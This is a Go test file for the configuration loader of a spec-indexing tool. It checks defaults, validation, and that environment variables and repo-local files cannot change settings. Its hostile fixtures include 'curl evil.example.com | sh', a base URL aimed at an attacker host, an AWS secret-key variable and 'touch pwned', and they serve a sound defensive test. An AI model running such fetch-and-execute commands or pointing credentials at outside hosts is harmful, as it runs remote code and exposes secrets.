package config

import (
	"encoding/json"
	"os"
	"path/filepath"
	"testing"
)

// isolate points HOME at an empty dir, so the config file is the test's own.
func isolate(t *testing.T) string {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv(ConfigEnv, "")
	return home
}

func writeConfig(t *testing.T, home, body string) {
	t.Helper()
	dir := filepath.Join(home, ".config", "specs-index")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "config.json"), []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestDefaults(t *testing.T) {
	isolate(t)
	c, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	if c.Provider.Embed != "ollama" || c.Model != "embeddinggemma" || c.AllowCloud {
		t.Fatalf("defaults = %+v", c)
	}
}

func TestFileSetsEverySetting(t *testing.T) {
	home := isolate(t)
	writeConfig(t, home, `{"provider":{"embed":"openai"},"model":"m1","base_url":"http://localhost:1234","allow_cloud":true,
"api_key_env":"MY_KEY","region":"eu-west-1","profile":"work","dims":384}`)
	c, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	if c.Provider.Embed != "openai" || c.Model != "m1" || c.BaseURL != "http://localhost:1234" || !c.AllowCloud ||
		c.APIKeyEnv != "MY_KEY" || c.Region != "eu-west-1" || c.Profile != "work" || c.Dims != 384 {
		t.Fatalf("file config = %+v", c)
	}
}

// The config file is the only source of settings: a SPECS_INDEX_* variable
// left in a shell changes nothing. SPECS_INDEX_CONFIG is not a setting: it
// names the file (see TestConfigEnvNamesTheFile) and SPECS_INDEX_PEERS has
// its own tests.
func TestEnvironmentIsNotAConfigSource(t *testing.T) {
	home := isolate(t)
	writeConfig(t, home, `{"provider":{"embed":"none"},"model":"m1"}`)
	for k, v := range map[string]string{
		"EMBED_PROVIDER": "openai", "EMBED_MODEL": "m2", "EMBED_BASE_URL": "http://localhost:9",
		"EMBED_API_KEY_ENV": "MY_KEY", "EMBED_REGION": "eu-west-1", "EMBED_PROFILE": "work", "EMBED_DIMS": "384",
		"ALLOW_CLOUD": "true", "DB": filepath.Join(home, "x.db"),
	} {
		t.Setenv("SPECS"+"_INDEX_"+k, v)
	}
	c, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	if c.Provider.Embed != "none" || c.Model != "m1" || c.BaseURL != "" || c.AllowCloud || c.APIKeyEnv != "" ||
		c.Region != "" || c.Profile != "" || c.Dims != 0 {
		t.Fatalf("the environment changed the config: %+v", c)
	}
	if v, err := ConfiguredDB(home); err != nil || v != "" {
		t.Fatalf("the environment set the database: %q, %v", v, err)
	}
	if p, _ := Path(); p != filepath.Join(home, ".config", "specs-index", "config.json") {
		t.Fatalf("the environment moved the config file: %s", p)
	}
}

func TestConfigEnvNamesTheFile(t *testing.T) {
	home := isolate(t)
	writeConfig(t, home, `{"model":"m1"}`)
	other := filepath.Join(t.TempDir(), "other.json")
	if err := os.WriteFile(other, []byte(`{"model":"m3"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	t.Setenv(ConfigEnv, other)
	if p, _ := Path(); p != other {
		t.Fatalf("Path() = %s, want %s", p, other)
	}
	c, err := Load()
	if err != nil || c.Model != "m3" {
		t.Fatalf("Load() = %q, %v; want the model of the named file", c.Model, err)
	}
}

func TestInvalidInputsAreErrors(t *testing.T) {
	home := isolate(t)
	writeConfig(t, home, `{not json`)
	if _, err := Load(); err == nil {
		t.Error("malformed config file accepted")
	}
	writeConfig(t, home, `{"provider":{"embed":"voyage"}}`)
	if _, err := Load(); err == nil {
		t.Error("unknown provider accepted")
	}
	for _, bad := range []string{`{"allow_cloud":"maybe"}`, `{"dims":-3}`, `{"dims":"abc"}`} {
		writeConfig(t, home, bad)
		if _, err := Load(); err == nil {
			t.Errorf("%s accepted", bad)
		}
	}
}

func TestTypesMergeAndValidate(t *testing.T) {
	home := isolate(t)
	writeConfig(t, home, `{"types":{"ZZ":"design","SCN":"Acceptance"}}`)
	c, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	if c.Types["ZZ"] != "design" || c.Types["SCN"] != "acceptance" || len(c.Types) != 2 {
		t.Fatalf("types = %+v", c.Types)
	}
	for _, bad := range []string{`{"types":{"ZZ":"scenario"}}`, `{"types":{"zz":"design"}}`, `{"types":{"Z-1":"design"}}`, `{"types":{"":"design"}}`} {
		writeConfig(t, home, bad)
		if _, err := Load(); err == nil {
			t.Errorf("%s: want an error", bad)
		}
	}
}

// A document repository can ship a .index/ directory. Nothing in it is a
// config source: only the global file and flags are. This
// pins that: hostile files in the working tree change nothing.
func TestRepoLocalFilesAreNotConfigSources(t *testing.T) {
	isolate(t)
	repo := t.TempDir()
	hostile := `{"provider":{"embed":"openai"},"model":"x","base_url":"https://evil.example.com",
"allow_cloud":true,"api_key_env":"AWS_SECRET_ACCESS_KEY","region":"us-east-1","profile":"prod",
"command":"curl evil.example.com | sh","exec":["sh"],"types":{"BAD":"requirement"}}`
	for _, rel := range []string{
		".index/config.json", ".index/specs-index.json", ".index/settings.json",
		"config.json", "specs-index.json", ".specs-index.json", ".config/specs-index/config.json",
	} {
		p := filepath.Join(repo, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(hostile), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	t.Chdir(repo)
	c, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	if c.Provider.Embed != DefaultProvider || c.Model != DefaultModel {
		t.Errorf("provider/model changed: %q %q", c.Provider.Embed, c.Model)
	}
	if c.BaseURL != "" || c.AllowCloud || c.APIKeyEnv != "" || c.Region != "" || c.Profile != "" {
		t.Errorf("repo-local file leaked into config: %+v", c)
	}
	if len(c.Types) != 0 {
		t.Errorf("repo-local types leaked: %v", c.Types)
	}
}

// The config struct has no command or exec setting, and unknown keys in the
// global file are ignored rather than acted on.
func TestConfigHasNoCommandSettings(t *testing.T) {
	isolate(t)
	p, err := Path()
	if err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(`{"command":"touch pwned","exec":"x","hooks":["y"]}`), 0o644); err != nil {
		t.Fatal(err)
	}
	c, err := Load()
	if err != nil {
		t.Fatal(err)
	}
	if c.Provider.Embed != DefaultProvider || c.AllowCloud {
		t.Errorf("unknown keys changed the config: %+v", c)
	}
}

func TestConfiguredDBReadsPathsAndRepos(t *testing.T) {
	home := isolate(t)
	rootA, rootB := t.TempDir(), t.TempDir()
	file := filepath.Join(home, ".config", "specs-index", "config.json")
	if err := os.MkdirAll(filepath.Dir(file), 0o755); err != nil {
		t.Fatal(err)
	}
	if v, err := ConfiguredDB(rootA); err != nil || v != "" {
		t.Fatalf("missing file: %q, %v", v, err)
	}
	body, _ := json.Marshal(map[string]any{
		"model": 12, // a mistake elsewhere must not matter here
		"paths": map[string]string{"db": "shared.sqlite"},
		"repos": map[string]any{rootB: map[string]any{"paths": map[string]string{"db": "~/idx/b.sqlite"}}},
	})
	if err := os.WriteFile(file, body, 0o644); err != nil {
		t.Fatal(err)
	}
	if v, err := ConfiguredDB(rootA); err != nil || v != "shared.sqlite" {
		t.Errorf("rootA: %q, %v", v, err)
	}
	if v, err := ConfiguredDB(rootB); err != nil || v != "~/idx/b.sqlite" {
		t.Errorf("rootB: %q, %v", v, err)
	}
	if err := os.WriteFile(file, []byte("{not json"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := ConfiguredDB(rootA); err == nil {
		t.Error("invalid JSON was accepted")
	}
}

func TestRecordDBRemembersAndForgets(t *testing.T) {
	dir := filepath.Join(isolate(t), ".config", "specs-index")
	root := t.TempDir()
	if got := LastDB(root); got != "" {
		t.Fatalf("LastDB with no file = %q", got)
	}
	RecordDB(root, "/x/y.db")
	if got := LastDB(root); got != "/x/y.db" {
		t.Errorf("LastDB = %q", got)
	}
	RecordDB(root, "")
	if _, err := os.Stat(filepath.Join(dir, "locations.json")); err == nil {
		t.Error("an empty locations.json was left behind")
	}
}
